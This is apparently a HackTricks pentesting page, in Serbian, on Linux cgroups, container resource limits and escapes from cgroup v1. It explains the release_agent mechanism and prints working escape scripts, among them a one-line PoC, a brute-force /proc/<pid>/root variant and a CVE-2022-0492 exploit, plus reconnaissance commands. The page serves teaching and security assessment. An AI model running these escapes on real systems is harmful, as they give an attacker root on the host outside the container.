# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Linux **контролне групе** су механизам језгра који се користи за груписање процеса ради обрачуна, ограничавања, одређивања приоритета и спровођења правила. Ако су именски простори углавном намењени изоловању приказа ресурса, cgroups су првенствено намењени управљању тиме **колико** тих ресурса група процеса може да троши и, у неким случајевима, **са којим класама ресурса** уопште може да ступи у интеракцију. Контејнери се непрекидно ослањају на cgroups, чак и када корисник никада не завири у њих, јер је готово сваком савременом извршном окружењу потребан начин да каже језгру: „ови процеси припадају овом радном оптерећењу и на њих се примењују ова правила о ресурсима“.

Зато механизми за контејнере смештају сваки нови контејнер у сопствено подстабло cgroup-а. Када се стабло процеса тамо нађе, извршно окружење може да ограничи меморију и број PID-ова, додели тежину употреби процесора, регулише улазно-излазне операције и ограничи приступ уређајима. У продукционом окружењу то је неопходно и за безбедност вишеструких корисника и за основно оперативно одржавање реда. Контејнер без смислених контрола ресурса може да исцрпи меморију, преплави систем процесима или монополизује процесор и улазно-излазне операције, чиме домаћин или суседна радна оптерећења постају нестабилни.

Са становишта безбедности, cgroups су важне на два засебна начина. Прво, лоша или непостојећа ограничења ресурса омогућавају једноставне нападе ускраћивањем услуге. Друго, неке функције cgroups-а, нарочито у старијим поставкама **cgroup v1** , историјски су представљале моћне механизме за излазак из контејнера када им се могло писати изнутра.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 у односу на v2

У употреби су два главна модела cgroups-а. **cgroup v1** излаже више хијерархија контролера, а старији описи експлоатација често се баве необичним, а понекад и превише моћним семантикама које су тамо доступне. **cgroup v2** уводи јединственију хијерархију и углавном чистије понашање. Савремене дистрибуције све више дају предност cgroup v2, али мешовита и застарела окружења и даље постоје, што значи да су оба модела и даље важна при прегледу система у стварној употреби.

Ова разлика је важна зато што су неке од најпознатијих прича о изласку из контејнера, попут злоупотребе **`release_agent`** , веома специфично повезане са старијим понашањем cgroup-а v1. Читалац који на блогу наиђе на експлоатацију cgroup-а, па је затим слепо примени на савремени систем који користи само cgroup v2, вероватно ће погрешно разумети шта је на циљном систему заиста могуће.

Za zloupotrebu ulaska u imenski prostor cgroup v2 pomoću nasleđenog deskriptora za migraciju, pogledajte [cgroup namespace](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Преглед

Најбржи начин да видите где се налази ваша тренутна љуска јесте:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Датотека `/proc/self/cgroup` приказује путање cgroup-а повезане са тренутним процесом. На савременом домаћину са cgroup v2 често ћете видети јединствену ставку. На старијим или хибридним домаћинима можете видети више путања контролера v1. Када сазнате путању, можете да прегледате одговарајуће датотеке унутар `/sys/fs/cgroup` да бисте видели ограничења и тренутну употребу ресурса.

На хосту са cgroup v2 корисне су следеће команде:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Ове датотеке показују који контролери постоје и који су делегирани подређеним cgroup групама. Овај модел делегирања је важан у окружењима без root привилегија и окружењима којима управља systemd, где извршно окружење може да контролише само подскуп функционалности cgroup-а који му надређена хијерархија заиста делегира.

## <span class="translation-source-anchor" id="lab"></span>Лабораторија

Један од начина да се cgroup групе посматрају у пракси јесте покретање контејнера са ограниченом меморијом:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Можете испробати и контејнер са ограниченим бројем PID-ова:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Ови примери су корисни јер помажу да се повеже заставица извршног окружења са интерфејсом датотека језгра. Извршно окружење не спроводи правило магијом; оно уписује одговарајућа подешавања cgroup-а, а затим препушта језгру да их спроведе над стаблом процеса.

## <span class="translation-source-anchor" id="runtime-usage"></span>Употреба у извршном окружењу

Docker, Podman, containerd и CRI-O се у свом уобичајеном раду ослањају на cgroup групе. Разлике обично нису у томе да ли користе cgroup групе, већ у томе **које подразумеване вредности бирају**, **како сарађују са systemd-ом**, **како функционише делегирање без root привилегија** и **колики део конфигурације контролише сам механизам, а колики слој оркестрације**.

У Kubernetes-у се захтеви за ресурсе и ограничења на крају претварају у конфигурацију cgroup-а на чвору. Пут од YAML-а за Pod до спровођења правила у језгру пролази кроз kubelet, CRI извршно окружење и OCI извршно окружење, али cgroup групе су и даље механизам језгра који на крају примењује правило. У окружењима Incus/LXC-а, cgroup групе се такође интензивно користе, посебно зато што системски контејнери често излажу богатије стабло процеса и подразумевају оперативна очекивања сличнија виртуелним машинама.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Погрешна конфигурација и пробоји

Класична прича о безбедности cgroup-а врти се око механизма **`release_agent` за cgroup v1** , у који је могуће уписивати. У том моделу, ако нападач може да уписује у одговарајуће датотеке cgroup-а, омогући `notify_on_release` и контролише путању сачувану у `release_agent`, језгро би могло да изврши путању коју је нападач изабрао у почетним именским просторима хоста када се cgroup испразни. Зато се у старијим текстовима толико пажње посвећује могућности уписивања у контролере cgroup-а, опцијама монтирања и условима везаним за именске просторе и могућности.

Чак и када `release_agent` није доступан, грешке у конфигурацији cgroup-а су и даље важне. Преширок приступ уређајима може учинити уређаје хоста доступним из контејнера. Недостајућа ограничења меморије и броја PID-ова могу једноставно извршавање кода претворити у DoS напад на хост. Слабо делегирање cgroup-а у сценаријима без root привилегија може и да наведе браниоце да погрешно претпоставе да ограничење постоји, иако извршно окружење никада није могло да га примени.

### <span class="translation-source-anchor" id="release_agent-background"></span>Позадина механизма `release_agent`

Техника `release_agent` примењује се само на **cgroup v1**. Основна идеја је да, када последњи процес у cgroup-у изађе и постављено је `notify_on_release=1`, језгро извршава програм чија је путања сачувана у `release_agent`. То извршавање се одвија у **почетним именским просторима хоста**, због чега уписиви `release_agent` постаје средство за бекство из контејнера.

Da bi tehnika uspela, napadaču su uglavnom potrebni:

- hijerarhija **cgroup v1** koja omogućava upis
- mogućnost pravljenja ili korišćenja podređene cgroup grupe
- mogućnost postavljanja vrednosti `notify_on_release`
- mogućnost upisivanja putanje u `release_agent`
- putanja koja se iz perspektive hosta razrešava do izvršne datoteke

### <span class="translation-source-anchor" id="classic-poc"></span>Klasični PoC

Istorijski PoC u jednom redu je:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Ovaj PoC upisuje putanju do korisnog sadržaja u `release_agent`, pokreće oslobađanje cgroup grupe, a zatim čita izlaznu datoteku koju je generisao host.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Pregled korak po korak

Istu ideju je lakše razumeti kada se razloži na korake.<sup>[[1]](#references)</sup>

1. Napravite cgroup grupu u koju može da se upisuje i pripremite je:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Odredite putanju na hostu koja odgovara sistemu datoteka kontejnera:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Postavite korisni sadržaj koji će biti vidljiv kroz putanju na hostu:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Pokrenite izvršavanje tako što ćete isprazniti cgroup grupu:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Efekат је izvrшавање korisnog sadržaja na hostu sa privilegijama root korisnika na hostu. U stvarnom eksploitu, korisni sadržaj obično zapisuje datoteku kao dokaz, pokreće obrnutu ljusku ili menja stanje hosta.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Varijanta sa relativnom putanjom pomoću `/proc/<pid>/root`

U nekim okruženjima putanja na hostu do sistema datoteka kontejnera nije očigledna ili je skriva upravljački program skladišta. U tom slučaju putanja do korisnog sadržaja može se izraziti pomoću `/proc/<pid>/root/...`, gde je `<pid>` PID procesa na hostu koji pripada procesu u trenutnom kontejneru. To je osnova varijante sa grubom pretragom relativne putanje:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Ovde je bitan trik oblik putanje, a ne sama gruba pretraga: `/proc/<pid>/root/...` omogućava kernelu da razreši datoteku unutar sistema datoteka kontejnera iz imenskog prostora hosta, čak i kada direktna putanja do skladišta na hostu unapred nije poznata.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Varijanta CVE-2022-0492

Godine 2022. CVE-2022-0492 je pokazao da se pri upisivanju u `release_agent` u cgroup v1 nije ispravno proveravalo da li postoji `CAP_SYS_ADMIN` u **početnom** korisničkom imenskom prostoru. Zbog toga je ova tehnika postala mnogo dostupnija na ranjivim kernelima, jer je proces u kontejneru koji je mogao da montira hijerarhiju cgroup mogao da upisuje u `release_agent`, a da prethodno nije imao privilegije u korisničkom imenskom prostoru hosta.<sup>[[3]](#references)</sup>

Минимални експлоит:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

На рањивом кернелу, хост извршава `/proc/self/exe` са привилегијама root корисника на хосту.

Да бисте практично проверили могућност злоупотребе, почните тако што ћете утврдити да ли окружење и даље излаже уписиве путање cgroup v1 или омогућава опасан приступ уређајима:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Ако је `release_agent` присутан и може да се уписује у њега, већ сте на терену класичног изласка из контејнера:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Ако путања cgroup-а сама по себи не омогућава излазак, следећа практична могућност је често ускраћивање услуге или извиђање:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Ове команде брзо показују да ли радно оптерећење може да покрене форк-бомбу, интензивно троши меморију или злоупотреби уписиви застарели интерфејс cgroup-а.

## <span class="translation-source-anchor" id="checks"></span>Provere

Приликом анализе циља, сврха провера cgroup-а је да се утврди који се модел cgroup-а користи, да ли контејнеру постоје видљиве уписиве путање контролера и да ли су стари механизми за излазак, попут `release_agent`, уопште релевантни.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Šta je ovde zanimljivo:

- Ако `mount | grep cgroup` прикаже **cgroup v1**, старија упутства за излазак из контејнера постају релевантнија.
- Ако `release_agent` постоји и доступан је, то одмах заслужује детаљнију истрагу.
- Ако је видљива хијерархија cgroup-а уписива, а контејнер има и моћне могућности, окружење заслужује много темељнију проверу.

Ако откријете **cgroup v1**, уписиве тачке монтирања контролера и контејнер који има и моћне могућности или слабу заштиту seccomp/AppArmor, ту комбинацију треба пажљиво испитати. cgroups се често сматрају досадном темом управљања ресурсима, али су историјски били део неких од најпоучнијих ланаца изласка из контејнера управо зато што граница између „контроле ресурса“ и „утицаја на хост“ није увек била тако јасна као што се претпостављало.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Podrazumevane postavke okruženja izvršavanja

| Okruženje izvršavanja / platforma | Podrazumevano stanje | Подразумевано понашање | Често ручно ублажавање |
| --- | --- | --- | --- |
| Docker Engine | Подразумевано омогућено | Контејнери се аутоматски смештају у cgroups; ограничења ресурса су опционална, осим ако се не задају помоћу заставица | изостављање `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Подразумевано омогућено | `--cgroups=enabled` је подразумевана вредност; подразумевани простор имена cgroup-а зависи од верзије cgroup-а (`private` за cgroup v2, `host` у неким конфигурацијама cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, мање рестриктиван приступ уређајима, `--privileged` |
| Kubernetes | Подразумевано омогућено преко окружења за извршавање | Извршно окружење чвора смешта подове и контејнере у cgroup групе; детаљна контрола ресурса зависи од `resources.requests` / `resources.limits` | изостављање захтева/ограничења ресурса, привилегован приступ уређајима, погрешна конфигурација извршног окружења на нивоу хоста |
| containerd / CRI-O | Подразумевано омогућено | cgroup групе су део уобичајеног управљања животним циклусом | директне конфигурације извршног окружења које ублажавају контролу уређаја или излажу за писање доступне застареле интерфејсе cgroup v1 |

Важна разлика је у томе што је **постојање cgroup групе** обично подразумевано, док су **корисна ограничења ресурса** често опционална, осим ако се изричито не конфигуришу.



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Разумевање изласка из Docker контејнера](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Излазак из привилегованог контејнера — control_groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Нова рањивост у Линуксу CVE-2022-0492 која погађа cgroups: могу ли контејнери да побегну?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
